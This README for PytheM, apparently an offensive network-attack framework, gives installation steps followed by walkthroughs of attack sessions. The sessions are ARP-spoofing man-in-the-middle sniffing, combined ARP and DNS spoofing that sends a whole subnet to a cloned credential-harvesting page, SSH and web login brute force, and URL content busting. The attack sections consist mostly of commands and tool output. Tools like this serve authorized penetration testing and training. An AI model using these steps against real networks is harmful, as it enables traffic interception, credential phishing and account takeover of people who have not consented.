#Installation

$sudo git clone https://github.com/m4n3dw0lf/PytheM/ <br />
(OPTIONAL)<br />
plug your Arduino Leonardo <br />
open the arduino IDE > Tools > Board then select Arduino Leonardo <br />
go to Tools> Serial port and check the serial port of the Arduino Leonardo <br />
press CTRL+O <br />
navigate to the directory: path/../PytheM/core/heart/jarvis/ <br />
select the jarvis.ino file then upload to the Arduino Leonardo. <br />
(CLOSE OPTIONAL) <br />

$cd PytheM<br/>

$sudo pip install -r requirements.txt <br />
(if NetfilterQueue error)<br />
$sudo apt-get update<br />
$sudo apt-get install build-essential python-dev libnetfilter-queue-dev<br />
$sudo pip install -r requirements.txt <br />
(Close NetfilterQueue error) <br />

(if PyAudio gcc error)<br />
$sudo apt-get update<br />
$sudo apt-get install libasound-dev libjack-jackd2-dev portaudio19-dev python-pyaudio<br />
$sudo pip install -r requiremenst.txt <br />
(Close PyAudio error) <br />

Now you are ready to rock:<br /> 
(Stay in the main directory to use all resources)<br />
$sudo ./pythem <br/>

#ARP spoofing - Man-in-the-middle HTTP

- commands:

 - pythem> set target<br/>
 - [+] Enter the target(s): 192.168.1.8<br/>
 - pythem> set interface<br/>
 - [+] Enter the interface: wlan0<br/>
 - pythem> set gateway<br/>
 - [+] Enter the gateway: 192.168.1.1<br/>
 - pythem> arpspoof start<br/>
 - [+] Setting the packet forwarding.<br/>
 - [+] Iptables redefined<br/>
 - [+] ARP spoofing initialized.<br/>
 - pythem> sniff<br/>
 - [+] Enter the filter: port 80<br/>

#ARP+DNS spoof - fake page redirect to credential harvester

(use SET or some site cloner to clone the site of your choice and host in the apache2)<br/> 

- commands:

 - pythem> set target<br/>
 - [+] Enter the target(s): 192.168.0.0/24<br/>
 - pythem> set interface<br/>
 - [+] Enter the interface: wlan0<br/>
 - pythem> set gateway<br/>
 - [+] Enter the gateway: 192.168.0.1<br/>
 - pythem> arpspoof start<br/>
 - [+] Setting the packet forwarding.<br/>
 - [+] Iptables redefined<br/>
 - [+] ARP spoofing initialized.<br/>
 - pythem> dnsspoof start<br/>
 - [+] Domain to be spoofed: www.google.com<br/>
 - [+] IP address to be redirected: 192.168.0.6<br/>
 - [+] DNS spoofing initialized<br/>
 - pythem> sniff<br/>
 - [+] Enter the filter: dns<br/>

#SSH Brute-Force attack

- commands:

 - pythem> service ssh start<br/>
 - pythem> set target<br/> 
 - [+] Enter the target(s): 127.0.0.1<br/>
 - pythem> set file<br/>
 - [+] Enter the path to the file: word.txt<br/>
 - pythem> brute-force ssh<br/>
 - [+] Enter the username to bruteforce: anon123<br/>

# Web page formulary brute-force

(First get the source of the web page formulary and get the id= parameter of the login and password)<br />
(Show the redirect results of the attempt so if goes to a different page may have worked.)<br />

- commands:

 - pythem> set target<br/>
 - [+] Enter the target(s): http://127.0.0.1/<br/>
 - pythem> set file<br/>
 - [+] Enter the path to the file: word.txt<br/>
 - pythem> brute-force webform<br/>
 - [+] Brute-Form authentication initialized.<br/>

 - [+] Enter the input id of the username box: vSIS_USUARIOID<br/>
 - [+] Enter the input id of the password box: vSIS_USUARIOSENHA<br/>
 - [+] Enter the username to brute-force the formulary: root<br/>

#URL content buster

- commands:

 - pythem> set target<br/>
 - [+] Enter the target(s): http://testphp.vulnweb.com/index.php?id=<br/>
 - pythem> set file<br/>
 - [+] Enter the path to the file: 1a100.txt<br/>
 - pythem> brute-force url<br/>
 - [+] Content URL bruter initialized.<br/>

